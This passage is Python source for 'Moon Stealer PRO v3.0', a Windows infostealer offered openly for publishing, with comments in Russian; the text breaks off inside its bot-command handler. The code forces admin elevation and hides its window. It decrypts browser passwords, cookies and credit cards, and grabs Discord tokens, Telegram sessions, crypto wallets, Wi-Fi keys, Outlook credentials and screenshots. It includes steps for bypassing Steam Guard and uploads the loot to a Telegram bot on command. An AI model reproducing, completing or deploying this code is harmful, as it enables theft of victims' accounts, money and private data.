
Далее, чистый код без персональных данных:

```python
# Moon Stealer PRO v3.0 — Чистый код для GitHub
# Замените TELEGRAM_TOKEN и CHAT_ID на свои значения

import sys, os, ctypes, datetime, json, base64, shutil, sqlite3, socket, subprocess, platform
import winreg, glob, re, tempfile, zipfile, time, xml.etree.ElementTree as ET
from urllib.request import Request, urlopen
from PIL import ImageGrab
from Crypto.Cipher import AES
import requests
from win32 import win32crypt

# ===== НАСТРОЙКИ (замените на свои) =====
TELEGRAM_TOKEN = "YOUR_BOT_TOKEN"
CHAT_ID = "YOUR_CHAT_ID"
MAX_FILE_SIZE = 49 * 1024 * 1024   # 49 МБ
# ====================

LOG = os.path.join(os.path.dirname(os.path.abspath(sys.argv[0])), "error.log")
def log(msg):
    try:
        with open(LOG, "a", encoding="utf-8") as f:
            f.write(f"{datetime.datetime.now()} - {msg}\n")
    except: pass

def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin()
    except:
        return False

def run_as_admin():
    try:
        ctypes.windll.shell32.ShellExecuteW(None, "runas", sys.executable, " ".join(sys.argv), None, 1)
    except:
        pass
    sys.exit(0)

# Автозапрос прав администратора
if not is_admin():
    run_as_admin()

if sys.executable.lower().endswith("python.exe"):
    try:
        ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
    except: pass

def safe(func, *args, **kwargs):
    try: return func(*args, **kwargs)
    except: return None

def copy_file_safe(src, dst):
    try:
        shutil.copy2(src, dst)
        return True
    except: return False

# ====== БРАУЗЕРЫ (Chromium) ======
def get_key(user_data):
    state = os.path.join(user_data, "Local State")
    if not os.path.isfile(state): return None
    try:
        with open(state, "r", encoding="utf-8") as f:
            encrypted_key = base64.b64decode(json.load(f)["os_crypt"]["encrypted_key"])[5:]
        return win32crypt.CryptUnprotectData(encrypted_key, None, None, None, 0)[1]
    except: return None

def decrypt(enc, key):
    if not enc.startswith(b'v10'): return None
    try:
        nonce = enc[3:15]
        ciphertext = enc[15:]
        aes = AES.new(key, AES.MODE_GCM, nonce=nonce)
        return aes.decrypt_and_verify(ciphertext[:-16], ciphertext[-16:]).decode('utf-8', errors='ignore')
    except: return None

def chromium(name, path, out):
    if not os.path.isdir(path): return
    profiles = [d for d in os.listdir(path) if d.startswith("Default") or d.startswith("Profile")] or ["Default"]
    key = get_key(path)
    if not key: return
    br = os.path.join(out, name)
    os.makedirs(br, exist_ok=True)
    for prof in profiles:
        pp = os.path.join(path, prof)
        # Куки
        cdb = os.path.join(pp, "Network", "Cookies")
        if not os.path.isfile(cdb): cdb = os.path.join(pp, "Cookies")
        if os.path.isfile(cdb):
            tmp = os.path.join(br, f"ck_{prof}.db")
            if copy_file_safe(cdb, tmp):
                try:
                    conn = sqlite3.connect(tmp)
                    cur = conn.cursor()
                    cur.execute("SELECT host_key, name, encrypted_value, path, expires_utc, is_secure FROM cookies")
                    netscape, tokens = [], []
                    for row in cur.fetchall():
                        host, name, enc_val, path, exp, sec = row
                        dec = decrypt(enc_val, key)
                        if dec:
                            netscape.append(f"{host}\t{'TRUE' if host.startswith('.') else 'FALSE'}\t{path}\t{'TRUE' if sec else 'FALSE'}\t{exp//1000000 if exp else '0'}\t{name}\t{dec}")
                            if any(t in name.lower() for t in ('token','session','auth','sid')):
                                tokens.append(f"{host}\t{name}\t{dec}")
                    conn.close()
                    if netscape:
                        with open(os.path.join(br, f"cookies_{prof}.txt"), "w", encoding="utf-8") as f:
                            f.write("# Netscape HTTP Cookie File\n"+"\n".join(netscape))
                    if tokens:
                        with open(os.path.join(br, f"tokens_{prof}.txt"), "w", encoding="utf-8") as f:
                            f.write("\n".join(tokens))
                except: pass
                safe(os.remove, tmp)
        # Пароли
        ldb = os.path.join(pp, "Login Data")
        if os.path.isfile(ldb):
            tmp = os.path.join(br, f"lg_{prof}.db")
            if copy_file_safe(ldb, tmp):
                try:
                    conn = sqlite3.connect(tmp)
                    cur = conn.cursor()
                    cur.execute("SELECT origin_url, username_value, password_value FROM logins")
                    logins = []
                    for url, user, pw in cur.fetchall():
                        pwd = decrypt(pw, key)
                        if pwd:
                            logins.append(f"URL: {url}\nLogin: {user}\nPassword: {pwd}\n")
                    conn.close()
                    if logins:
                        with open(os.path.join(br, f"passwords_{prof}.txt"), "w", encoding="utf-8") as f:
                            f.write("\n".join(logins))
                except: pass
                safe(os.remove, tmp)
        wdb = os.path.join(pp, "Web Data")
        if os.path.isfile(wdb):
            # Автозаполнение
            tmp = os.path.join(br, f"autofill_{prof}.db")
            if copy_file_safe(wdb, tmp):
                try:
                    conn = sqlite3.connect(tmp)
                    cur = conn.cursor()
                    cur.execute("SELECT name, value FROM autofill")
                    fills = [f"{n}: {v}" for n, v in cur.fetchall()]
                    conn.close()
                    if fills:
                        with open(os.path.join(br, f"autofill_{prof}.txt"), "w", encoding="utf-8") as f:
                            f.write("\n".join(fills))
                except: pass
                safe(os.remove, tmp)
            # Карты
            tmp = os.path.join(br, f"card_{prof}.db")
            if copy_file_safe(wdb, tmp):
                try:
                    conn = sqlite3.connect(tmp)
                    cur = conn.cursor()
                    cur.execute("SELECT name_on_card, expiration_month, expiration_year, card_number_encrypted FROM credit_cards")
                    cards = []
                    for name, mo, yr, enc in cur.fetchall():
                        num = decrypt(enc, key)
                        if num:
                            cards.append(f"Name: {name}\nCard: {num}\nExp: {mo}/{yr}\n")
                    conn.close()
                    if cards:
                        with open(os.path.join(br, f"cards_{prof}.txt"), "w", encoding="utf-8") as f:
                            f.write("\n".join(cards))
                except: pass
                safe(os.remove, tmp)
        # История
        hist_db = os.path.join(pp, "History")
        if os.path.isfile(hist_db):
            tmp = os.path.join(br, f"history_{prof}.db")
            if copy_file_safe(hist_db, tmp):
                try:
                    conn = sqlite3.connect(tmp)
                    cur = conn.cursor()
                    cur.execute("SELECT url, title, last_visit_time FROM urls ORDER BY last_visit_time DESC LIMIT 200")
                    lines = [f"{url} | {title}" for url, title, t in cur.fetchall()]
                    conn.close()
                    if lines:
                        with open(os.path.join(br, f"history_{prof}.txt"), "w", encoding="utf-8") as f:
                            f.write("\n".join(lines))
                except: pass
                safe(os.remove, tmp)
        # Закладки
        bm_file = os.path.join(pp, "Bookmarks")
        if os.path.isfile(bm_file):
            safe(shutil.copy2, bm_file, os.path.join(br, f"bookmarks_{prof}.json"))

def firefox(out):
    profs = os.path.join(os.environ["APPDATA"], "Mozilla", "Firefox", "Profiles")
    if not os.path.isdir(profs): return
    ff = os.path.join(out, "Firefox")
    os.makedirs(ff, exist_ok=True)
    for p in os.listdir(profs):
        pp = os.path.join(profs, p)
        for fn in ["logins.json","key4.db","key3.db","cookies.sqlite","places.sqlite","formhistory.sqlite","autofill-profiles.json"]:
            src = os.path.join(pp, fn)
            if os.path.isfile(src): safe(shutil.copy2, src, os.path.join(ff, f"{p}_{fn}"))

# ====== ФУНКЦИИ СБОРА ======
def wifi_passwords(out):
    lines = []
    try:
        profiles = subprocess.check_output("netsh wlan show profiles", shell=True).decode('cp866', errors='ignore')
        ssids = re.findall(r"Все профили пользователей\s*:\s*(.+?)\r?\n", profiles)
        if not ssids: ssids = re.findall(r"All User Profile\s*:\s*(.+?)\r?\n", profiles)
        for ssid in ssids:
            ssid = ssid.strip()
            if ssid:
                try:
                    info = subprocess.check_output(f'netsh wlan show profile name="{ssid}" key=clear', shell=True).decode('cp866', errors='ignore')
                    key = re.search(r"Содержимое ключа\s*:\s*(.+?)\r?\n", info)
                    if not key: key = re.search(r"Key Content\s*:\s*(.+?)\r?\n", info)
                    pwd = key.group(1).strip() if key else "Нет пароля"
                    lines.append(f"SSID: {ssid}\nPassword: {pwd}\n")
                except: pass
    except: pass
    if not lines:
        try:
            subprocess.run(f'netsh wlan export profile key=clear folder="{out}"', shell=True, capture_output=True)
            for xml in glob.glob(os.path.join(out, "Wi-Fi-*.xml")):
                try:
                    tree = ET.parse(xml); root = tree.getroot()
                    ssid = root.find(".//name").text; key = root.find(".//keyMaterial").text
                    lines.append(f"SSID: {ssid}\nPassword: {key}\n")
                except: pass
                safe(os.remove, xml)
        except: pass
    if not lines:
        try:
            key = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\NetworkList\Profiles")
            for i in range(winreg.QueryInfoKey(key)[0]):
                subkey = winreg.OpenKey(key, winreg.EnumKey(key, i))
                try: name = winreg.QueryValueEx(subkey, "ProfileName")[0]; lines.append(f"SSID: {name}\nPassword: Требуются права администратора\n")
                except: pass
            winreg.CloseKey(key)
        except: pass
    if lines:
        with open(os.path.join(out, "wifi_passwords.txt"), "w", encoding="utf-8") as f: f.write("\n".join(lines))
    else:
        with open(os.path.join(out, "wifi_passwords.txt"), "w", encoding="utf-8") as f: f.write("Wi‑Fi сети не найдены.\n")

def filezilla(out):
    paths = [
        os.path.join(os.environ["APPDATA"], "FileZilla", "sitemanager.xml"),
        os.path.join(os.environ["APPDATA"], "FileZilla", "recentservers.xml"),
        os.path.join(os.environ["LOCALAPPDATA"], "FileZilla", "sitemanager.xml"),
    ]
    fz = os.path.join(out, "FileZilla")
    for p in paths:
        if os.path.isfile(p):
            os.makedirs(fz, exist_ok=True)
            safe(shutil.copy2, p, os.path.join(fz, os.path.basename(p)))

def installed_programs(out):
    res = set()
    for uninstall in [r"SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall",
                      r"SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall"]:
        try:
            key = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, uninstall)
            for i in range(winreg.QueryInfoKey(key)[0]):
                subkey = winreg.OpenKey(key, winreg.EnumKey(key, i))
                try: name = winreg.QueryValueEx(subkey, "DisplayName")[0]; res.add(name)
                except: pass
            winreg.CloseKey(key)
        except: pass
    if res:
        with open(os.path.join(out, "installed_programs.txt"), "w", encoding="utf-8") as f: f.write("\n".join(sorted(res)))

def steam_games(out):
    try:
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Valve\Steam")
        steam_path = winreg.QueryValueEx(key, "SteamPath")[0]; winreg.CloseKey(key)
    except: steam_path = None
    if not steam_path: return
    lib_file = os.path.join(steam_path, "steamapps", "libraryfolders.vdf")
    if not os.path.isfile(lib_file): return
    lib_folders = [os.path.join(steam_path, "steamapps")]
    try:
        with open(lib_file, "r", encoding="utf-8") as f:
            for line in f:
                m = re.search(r'"path"\s+"(.+?)"', line)
                if m: lib_folders.append(os.path.join(m.group(1).replace("\\\\", "\\"), "steamapps"))
    except: pass
    games = []
    for lib in lib_folders:
        if not os.path.isdir(lib): continue
        for mf in glob.glob(os.path.join(lib, "appmanifest_*.acf")):
            try:
                with open(mf, "r", encoding="utf-8") as f: data = f.read()
                name = re.search(r'"name"\s+"(.+?)"', data); appid = re.search(r'"appid"\s+"(\d+)"', data)
                size = re.search(r'"SizeOnDisk"\s+"(\d+)"', data)
                if name:
                    entry = f"AppID: {appid.group(1) if appid else '?'} | {name.group(1)}"
                    if size: entry += f" | {int(size.group(1))/1024**3:.2f} GB"
                    games.append(entry)
            except: pass
    if games:
        with open(os.path.join(out, "steam_games.txt"), "w", encoding="utf-8") as f: f.write("\n".join(games))

def clipboard_text(out):
    try:
        import win32clipboard
        win32clipboard.OpenClipboard()
        data = win32clipboard.GetClipboardData(); win32clipboard.CloseClipboard()
        with open(os.path.join(out, "clipboard.txt"), "w", encoding="utf-8") as f: f.write(data)
    except: pass

def process_list(out):
    try:
        procs = subprocess.check_output("tasklist /fo csv /nh", shell=True).decode()
        with open(os.path.join(out, "processes.txt"), "w", encoding="utf-8") as f: f.write(procs)
    except: pass

def system_info(out):
    info = f"Host: {socket.gethostname()}\nIP: {socket.gethostbyname(socket.gethostname())}\n"
    try: info += f"Public IP: {urlopen(Request('https://api.ipify.org'), timeout=10).read().decode()}\n"
    except: info += "Public IP: N/A\n"
    info += f"OS: {platform.platform()}\n"
    try:
        serial = subprocess.check_output("wmic bios get serialnumber", shell=True, creationflags=subprocess.CREATE_NO_WINDOW).decode().split("\n")[1].strip()
        info += f"BIOS Serial: {serial}\n"
    except: pass
    try:
        macs = subprocess.check_output("getmac /v", shell=True, creationflags=subprocess.CREATE_NO_WINDOW).decode()
        info += f"MACs:\n{macs}\n"
    except: pass
    try:
        board = subprocess.check_output("wmic baseboard get product", shell=True, creationflags=subprocess.CREATE_NO_WINDOW).decode().split("\n")[1].strip()
        info += f"Motherboard: {board}\n"
    except: pass
    try:
        key_out = subprocess.check_output("wmic path softwarelicensingservice get OA3xOriginalProductKey", shell=True, creationflags=subprocess.CREATE_NO_WINDOW).decode().split("\n")[1].strip()
        if key_out: info += f"Windows Product Key: {key_out}\n"
    except: pass
    with open(os.path.join(out, "system_deep.txt"), "w", encoding="utf-8") as f: f.write(info)

def sensitive_files_search(out):
    exts = [".kdbx", ".pfx", ".pem", ".key", ".wallet", ".dat", ".ovpn", ".conf", ".rdp", ".ssh"]
    search_roots = [os.environ["USERPROFILE"], os.environ["APPDATA"], os.environ["LOCALAPPDATA"]]
    result = []
    for root in search_roots:
        if not os.path.exists(root): continue
        for dirpath, dirnames, filenames in os.walk(root):
            for f in filenames:
                if any(f.endswith(ext) for ext in exts) or f in ["id_rsa", "id_ed25519"]:
                    result.append(os.path.join(dirpath, f))
            if len(dirpath) > 200: dirnames.clear()
    if result:
        with open(os.path.join(out, "sensitive_files.txt"), "w", encoding="utf-8") as f: f.write("\n".join(result))

def discord_tokens(out):
    toks = set()
    for app in ["discord", "discordptb", "discordcanary", "discorddevelopment"]:
        ldb = os.path.join(os.environ["APPDATA"], app, "Local Storage", "leveldb")
        if os.path.isdir(ldb):
            for f in os.listdir(ldb):
                if f.endswith((".ldb", ".log")):
                    try:
                        with open(os.path.join(ldb, f), "r", encoding="utf-8", errors="ignore") as fp:
                            toks.update(re.findall(r"[\w-]{24}\.[\w-]{6}\.[\w-]{27}", fp.read()))
                    except: pass
    browsers = {
        "Chrome": os.path.join(os.environ["LOCALAPPDATA"], "Google", "Chrome", "User Data"),
        "Edge": os.path.join(os.environ["LOCALAPPDATA"], "Microsoft", "Edge", "User Data"),
        "Opera": os.path.join(os.environ["APPDATA"], "Opera Software", "Opera Stable"),
        "OperaGX": os.path.join(os.environ["APPDATA"], "Opera Software", "Opera GX Stable"),
        "Brave": os.path.join(os.environ["LOCALAPPDATA"], "BraveSoftware", "Brave-Browser", "User Data"),
        "Yandex": os.path.join(os.environ["LOCALAPPDATA"], "Yandex", "YandexBrowser", "User Data"),
        "Chromium": os.path.join(os.environ["LOCALAPPDATA"], "Chromium", "User Data"),
        "Vivaldi": os.path.join(os.environ["LOCALAPPDATA"], "Vivaldi", "User Data"),
    }
    for name, ud in browsers.items():
        if not os.path.isdir(ud): continue
        for item in os.listdir(ud):
            pp = os.path.join(ud, item)
            if not os.path.isdir(pp): continue
            ldb = os.path.join(pp, "Local Storage", "leveldb")
            if os.path.isdir(ldb):
                for file in os.listdir(ldb):
                    if file.endswith((".ldb", ".log")):
                        try:
                            with open(os.path.join(ldb, file), "r", encoding="utf-8", errors="ignore") as fp:
                                toks.update(re.findall(r"[\w-]{24}\.[\w-]{6}\.[\w-]{27}", fp.read()))
                        except: pass
    if toks:
        d = os.path.join(out, "Discord")
        os.makedirs(d, exist_ok=True)
        with open(os.path.join(d, "tokens.txt"), "w", encoding="utf-8") as f: f.write("\n".join(toks))
        return True
    return False

# ====== ПОИСК TELEGRAM СЕССИИ ПО ВСЕМ ДИСКАМ ======
def find_tdata_all():
    candidates = []
    standard = os.path.join(os.environ["APPDATA"], "Telegram Desktop", "tdata")
    if os.path.isdir(standard) and os.path.isfile(os.path.join(standard, "key_data")):
        candidates.append(standard)
    users_dir = os.path.join(os.environ["SYSTEMDRIVE"], "Users")
    if os.path.isdir(users_dir):
        for user in os.listdir(users_dir):
            p = os.path.join(users_dir, user, "AppData", "Roaming", "Telegram Desktop", "tdata")
            if os.path.isdir(p) and os.path.isfile(os.path.join(p, "key_data")):
                candidates.append(p)
    for drive in range(ord('C'), ord('Z')+1):
        d = chr(drive) + ":\\"
        if not os.path.exists(d): continue
        patterns = [
            os.path.join(d, "Telegram Desktop", "tdata"),
            os.path.join(d, "PortableApps", "TelegramDesktop", "tdata"),
            os.path.join(d, "Program Files", "Telegram Desktop", "tdata"),
            os.path.join(d, "Program Files (x86)", "Telegram Desktop", "tdata"),
        ]
        for pat in patterns:
            if os.path.isdir(pat) and os.path.isfile(os.path.join(pat, "key_data")):
                candidates.append(pat)
    uniq = []
    for c in candidates:
        if c not in uniq:
            uniq.append(c)
    return uniq

def telegram_session(out):
    subprocess.run("taskkill /f /im Telegram.exe", shell=True, capture_output=True)
    time.sleep(1)
    tdata_paths = find_tdata_all()
    if not tdata_paths:
        return False
    dst_root = os.path.join(out, "Telegram")
    os.makedirs(dst_root, exist_ok=True)
    for idx, src in enumerate(tdata_paths):
        if src == os.path.join(os.environ["APPDATA"], "Telegram Desktop", "tdata"):
            folder_name = "standard"
        else:
            parts = src.split(os.sep)
            if "Users" in parts:
                idx_user = parts.index("Users") + 1
                folder_name = parts[idx_user] if idx_user < len(parts) else f"session_{idx}"
            else:
                folder_name = f"session_{idx}"
        dst = os.path.join(dst_root, folder_name)
        os.makedirs(dst, exist_ok=True)
        copied = False
        try:
            shutil.copytree(src, dst, dirs_exist_ok=True)
            copied = True
        except:
            for root, dirs, files in os.walk(src):
                rel = os.path.relpath(root, src)
                target = os.path.join(dst, rel) if rel != '.' else dst
                os.makedirs(target, exist_ok=True)
                for file in files:
                    s = os.path.join(root, file)
                    d = os.path.join(target, file)
                    try:
                        with open(s, "rb") as f: data = f.read()
                        with open(d, "wb") as f: f.write(data)
                        copied = True
                    except: pass
        if not copied:
            try:
                subprocess.run(["robocopy", src, dst, "/E", "/COPY:DAT", "/R:0", "/W:0", "/NP", "/NFL", "/NDL", "/NJH", "/NJS"], shell=False, capture_output=True)
                if not os.listdir(dst):
                    safe(shutil.rmtree, dst)
            except: pass
    if os.path.isdir(dst_root) and any(os.listdir(os.path.join(dst_root, d)) for d in os.listdir(dst_root)):
        return True
    return False

# ====== УЛУЧШЕННЫЙ ПОИСК STEAM ПО ВСЕМ ДИСКАМ ======
def find_steam_path():
    for p in [r"C:\Program Files (x86)\Steam", r"D:\Steam", r"E:\Steam", r"F:\Steam"]:
        if os.path.isfile(os.path.join(p, "Steam.exe")):
            return p
    for drive in range(ord('C'), ord('Z')+1):
        d = chr(drive) + ":\\"
        if not os.path.exists(d): continue
        try:
            for root, dirs, files in os.walk(d):
                if "Steam.exe" in files:
                    return root
                if len(root) > 100: dirs.clear()
        except: continue
    return None

def steam_guard(out):
    sp = find_steam_path()
    if not sp:
        return False, False
    st = os.path.join(out, "Steam")
    os.makedirs(st, exist_ok=True)
    ssfn_found = False
    for f in glob.glob(os.path.join(sp, "ssfn*")):
        safe(shutil.copy2, f, st)
        ssfn_found = True
    config_dir = os.path.join(sp, "config")
    if os.path.isdir(config_dir):
        safe(shutil.copytree, config_dir, os.path.join(st, "config"), ignore=shutil.ignore_patterns("*.exe","*.dll"))
    cfg_file = os.path.join(sp, "config", "config.vdf")
    if os.path.isfile(cfg_file):
        safe(shutil.copy2, cfg_file, os.path.join(st, "config.vdf"))
    with open(os.path.join(st, "steam_info.txt"), "w", encoding="utf-8") as sf:
        if ssfn_found:
            sf.write("✅ SSFN файлы присутствуют — возможен вход без кода.\n")
            sf.write("1. Скопируй ВСЕ файлы из этого архива в папку Steam (заменив существующие).\n")
            sf.write("2. Запусти Steam – аккаунт откроется без пароля и кода.\n")
            sf.write("3. Не заходи на VAC-сервера, используй оффлайн-режим.\n")
        else:
            sf.write("⚠️ SSFN файлы не найдены – вход без кода невозможен.\n")
            sf.write("Отправлены только config-файлы. Они могут помочь при социальной инженерии.\n")
            sf.write("Для обхода Steam Guard необходим файл SSFN, который создаётся после нажатия «Запомнить меня».\n")
    return True, ssfn_found

def wallets_data(out):
    paths = {
        "Exodus": os.path.join(os.environ["APPDATA"], "Exodus"),
        "Atomic": os.path.join(os.environ["APPDATA"], "atomic"),
        "Electrum": os.path.join(os.environ["APPDATA"], "Electrum"),
        "MetaMask": os.path.join(os.environ["LOCALAPPDATA"], "Google", "Chrome", "User Data", "Default", "Local Extension Settings", "nkbihfbeogaeaoehlefnkodbefgpgknn"),
        "Phantom": os.path.join(os.environ["LOCALAPPDATA"], "Google", "Chrome", "User Data", "Default", "Local Extension Settings", "bfnaelmomeimhlpmgjnjophhpkkoljpa"),
    }
    wd = os.path.join(out, "Wallets")
    for name, p in paths.items():
        if os.path.isdir(p): safe(shutil.copytree, p, os.path.join(wd, name))

def outlook_passwords(out):
    try:
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Office\16.0\Outlook\Profiles")
        for i in range(winreg.QueryInfoKey(key)[0]):
            profile = winreg.EnumKey(key, i)
            subkey_path = profile + "\\9375CFF0413111d3B88A00104B2A6676}\\00000001"
            try:
                subkey = winreg.OpenKey(key, subkey_path)
                email = winreg.QueryValueEx(subkey, "Email")[0]
                password_enc = winreg.QueryValueEx(subkey, "Password")[0]
                password = win32crypt.CryptUnprotectData(password_enc, None, None, None, 0)[1].decode()
                with open(os.path.join(out, "outlook_accounts.txt"), "a", encoding="utf-8") as f:
                    f.write(f"Email: {email}\nPassword: {password}\n\n")
            except: pass
        winreg.CloseKey(key)
    except: pass

def thunderbird_profiles(out):
    base = os.path.join(os.environ["APPDATA"], "Thunderbird", "Profiles")
    if not os.path.isdir(base): return
    for profile in os.listdir(base):
        pp = os.path.join(base, profile)
        for fn in ["logins.json","key4.db","cert9.db","pkcs11.txt"]:
            src = os.path.join(pp, fn)
            if os.path.isfile(src):
                dest = os.path.join(out, "Thunderbird", profile)
                os.makedirs(dest, exist_ok=True)
                safe(shutil.copy2, src, os.path.join(dest, fn))

def minecraft_session(out):
    mc = os.path.join(os.environ["APPDATA"], ".minecraft", "launcher_profiles.json")
    if os.path.isfile(mc):
        dest = os.path.join(out, "Minecraft")
        os.makedirs(dest, exist_ok=True)
        safe(shutil.copy2, mc, os.path.join(dest, "launcher_profiles.json"))

def epic_games_data(out):
    base = os.path.join(os.environ["LOCALAPPDATA"], "EpicGamesLauncher", "Saved")
    for root, dirs, files in os.walk(base):
        for f in files:
            if f.endswith((".log", ".ini", ".json")):
                dest = os.path.join(out, "EpicGames", os.path.relpath(root, base))
                os.makedirs(dest, exist_ok=True)
                safe(shutil.copy2, os.path.join(root, f), os.path.join(dest, f))

def vpn_configs(out):
    vpn_paths = {
        "OpenVPN": os.path.join(os.environ["USERPROFILE"], "OpenVPN", "config"),
        "WireGuard": os.path.join(os.environ["PROGRAMDATA"], "WireGuard"),
        "ProtonVPN": os.path.join(os.environ["LOCALAPPDATA"], "ProtonVPN"),
        "NordVPN": os.path.join(os.environ["LOCALAPPDATA"], "NordVPN"),
    }
    for name, p in vpn_paths.items():
        if os.path.isdir(p):
            dest = os.path.join(out, "VPN", name)
            safe(shutil.copytree, p, dest, ignore=shutil.ignore_patterns("*.exe", "*.dll"))

def rdp_connections(out):
    rdp_base = os.path.join(os.environ["USERPROFILE"], "Documents", "Default.rdp")
    if os.path.isfile(rdp_base): safe(shutil.copy2, rdp_base, os.path.join(out, "Default.rdp"))
    try:
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Terminal Server Client\Servers")
        hosts = []
        for i in range(winreg.QueryInfoKey(key)[0]): hosts.append(winreg.EnumKey(key, i))
        winreg.CloseKey(key)
        with open(os.path.join(out, "rdp_hosts.txt"), "w") as f: f.write("\n".join(hosts))
    except: pass

def screenshot_take(out):
    try:
        ImageGrab.grab(all_screens=True).save(os.path.join(out, "screenshot.png"))
        return True
    except: return False

# ====== ОТПРАВКА ======
def send_msg(text):
    try:
        requests.post(f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/sendMessage",
                      json={"chat_id": CHAT_ID, "text": text, "parse_mode": "HTML"}, timeout=10)
    except: pass

def send_file_tg(file_path):
    url = f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/sendDocument"
    try:
        with open(file_path, "rb") as f:
            resp = requests.post(url, data={"chat_id": CHAT_ID}, files={"document": f}, timeout=60)
            return resp.json().get("ok", False)
    except: return False

def send_photo_tg(file_path):
    url = f"https://api.telegram.org/bot{TELEGRAM_TOKEN}/sendPhoto"
    try:
        with open(file_path, "rb") as f:
            resp = requests.post(url, data={"chat_id": CHAT_ID}, files={"photo": f}, timeout=60)
            return resp.json().get("ok", False)
    except: return False

def create_and_send_zip(source_folder, zip_name, category_name, timestamp):
    if not os.path.isdir(source_folder) or not os.listdir(source_folder): return False
    zip_path = os.path.join(tempfile.gettempdir(), f"{zip_name}_{timestamp}.zip")
    try:
        with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as zf:
            for root, dirs, files in os.walk(source_folder):
                for file in files:
                    full = os.path.join(root, file)
                    arcname = os.path.relpath(full, source_folder)
                    zf.write(full, arcname)
        size = os.path.getsize(zip_path)
        if size <= MAX_FILE_SIZE:
            if send_file_tg(zip_path):
                log(f"{category_name} sent ({size} bytes)")
                return True
        else:
            log(f"{category_name} too large ({size} bytes), skipped")
    finally:
        safe(os.remove, zip_path)
    return False

# ====== КОМАНДЫ БОТА ======
def handle_command(cmd):
    ts = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
    base = os.path.join(tempfile.gettempdir(), f"wd_{ts}")
    os.makedirs(base, exist_ok=True)

    try:
        if cmd == "/screenshot":
            if screenshot_take(base):
                send_photo_tg(os.path.join(base, "screenshot.png"))
                send_msg("📸 Скриншот отправлен.")
            else:
                send_msg("❌ Не удалось сделать скриншот.")
            return

        if cmd == "/passwords":
            browsers = {
                "Chrome": os.path.join(os.environ["LOCALAPPDATA"], "Google", "Chrome", "User Data"),
                "Edge": os.path.join(os.environ["LOCALAPPDATA"], "Microsoft", "Edge", "User Data"),
                "Opera": os.path.join(os.environ["APPDATA"], "Opera Software", "Opera Stable"),
                "Brave": os.path.join(os.environ["LOCALAPPDATA"], "BraveSoftware", "Brave-Browser", "User Data"),
            }
            br_out = os.path.join(base, "Browsers")
            for name, path in browsers.items(): safe(chromium, name, path, br_out)
            pwd_dir = os.path.join(base, "Passwords")
            os.makedirs(pwd_dir, exist_ok=True)
            found_any = False
            for root, dirs, files in os.walk(br_out):
                for file in files:
                    if "passwords" in file.lower():
                        safe(shutil.copy2, os.path.join(root, file), pwd_dir)
                        found_any = True
            if found_any and os.listdir(pwd_dir):
                if create_and_send_zip(pwd_dir, "passwords", "Пароли браузеров", ts):
                    send_msg("🔐 Пароли отправлены.")
                else:
                    send_msg("❌ Не удалось отправить пароли.")
            else:
                send_msg("❌ Пароли не найдены.")
            return

        if cmd == "/cookies":
            browsers = {
                "Chrome": os.path.join(os.environ["LOCALAPPDATA"], "Google", "Chrome", "User Data"),
                "Edge": os.path.join(os.environ["LOCALAPPDATA"], "Microsoft", "Edge", "User Data"),
                "Opera": os.path.join(os.environ["APPDATA"], "Opera Software", "Opera Stable"),
                "Brave": os.path.join(os.environ["LOCALAPPDATA"], "BraveSoftware", "Brave-Browser", "User Data"),
            }
            br_out = os.path.join(base, "Browsers")
            for name, path in browsers.items(): safe(chromium, name, path, br_out)
            ck_dir = os.path.join(base, "Cookies")
            os.makedirs(ck_dir, exist_ok=True)
            found_any = False
            for root, dirs, files in os.walk(br_out):
                for file in files:
                    if "cookies" in file.lower():
                        safe(shutil.copy2, os.path.join(root, file), ck_dir)
                        found_any = True
            if found_any and os.listdir(ck_dir):
                if create_and_send_zip(ck_dir, "cookies", "Куки", ts):
                    send_msg("🍪 Куки отправлены.")
                else:
                    send_msg("❌ Не удалось отправить куки.")
            else:
                send_msg("❌ Куки не найдены.")
            return

        if cmd == "/discord":
            if discord_tokens(base):
                if send_file_tg(os.path.join(base, "Discord", "tokens.txt")):
                    send_msg("🎧 Токены Discord отправлены.")
                else:
                    send_msg("❌ Не удалось отправить токены Discord.")
            else:
                send_msg("❌ Токены Discord не найдены.")
            return

        if cmd == "/telegram":
            if telegram_session(base):
                if create_and_send_zip(os.path.join(base, "Telegram"), "telegram_tdata", "Сессия Telegram", ts):
                    send_msg("📱 Сессия Telegram отправлена.")
                else:
                    send_msg("❌ Не удалось отправить сессию Telegram.")
            else:
                send_msg("❌ Сессия Telegram не найдена.")
            return

        if cmd == "/steam":
            success, ssfn = steam_guard(base)
            if success:
                if create_and_send_zip(os.path.join(base, "Steam"), "steam", "Steam Guard", ts):
                    if ssfn:
                        send_msg("🎮 Steam Guard файлы отправлены (SSFN найдены).")
                    else:
                        send_msg("⚠️ Steam Guard файлы отправлены, но SSFN отсутствуют (обход невозможен).")
                else:
                    send_msg("❌ Не удалось отправить Steam Guard.")
            else:
                send_msg("❌ Steam Guard файлы не найдены (Steam не установлен).")
            return

        if cmd == "/wifi":
            wifi_passwords(base)
            fpath = os.path.join(base, "wifi_passwords.txt")
            if os.path.isfile(fpath) and os.path.getsize(fpath) > 0:
                if send_file_tg(fpath):
                    send_msg("📡 Wi‑Fi пароли отправлены.")
                else:
                    send_msg("❌ Не удалось отправить Wi‑Fi пароли.")
            else:
                send_msg("❌ Wi‑Fi пароли не найдены.")
            return

        if cmd == "/system":
            system_info(base)
            fpath = os.path.join(base, "system_deep.txt")
            if os.path.isfile(fpath) and os.path.getsize(fpath) > 0:
                if send_file_tg(fpath):
                    send_msg("🖥️ Информация о системе отправлена.")
                else:
                    send_msg("❌ Не удалось отправить информацию о системе.")
            else:
                send_msg("❌ Информация о системе не собрана.")
            return

        if cmd == "/processes":
            process_list(base)
            fpath = os.path.join(base, "processes.txt")
            if os.path.isfile(fpath) and os.path.getsize(fpath) > 0:
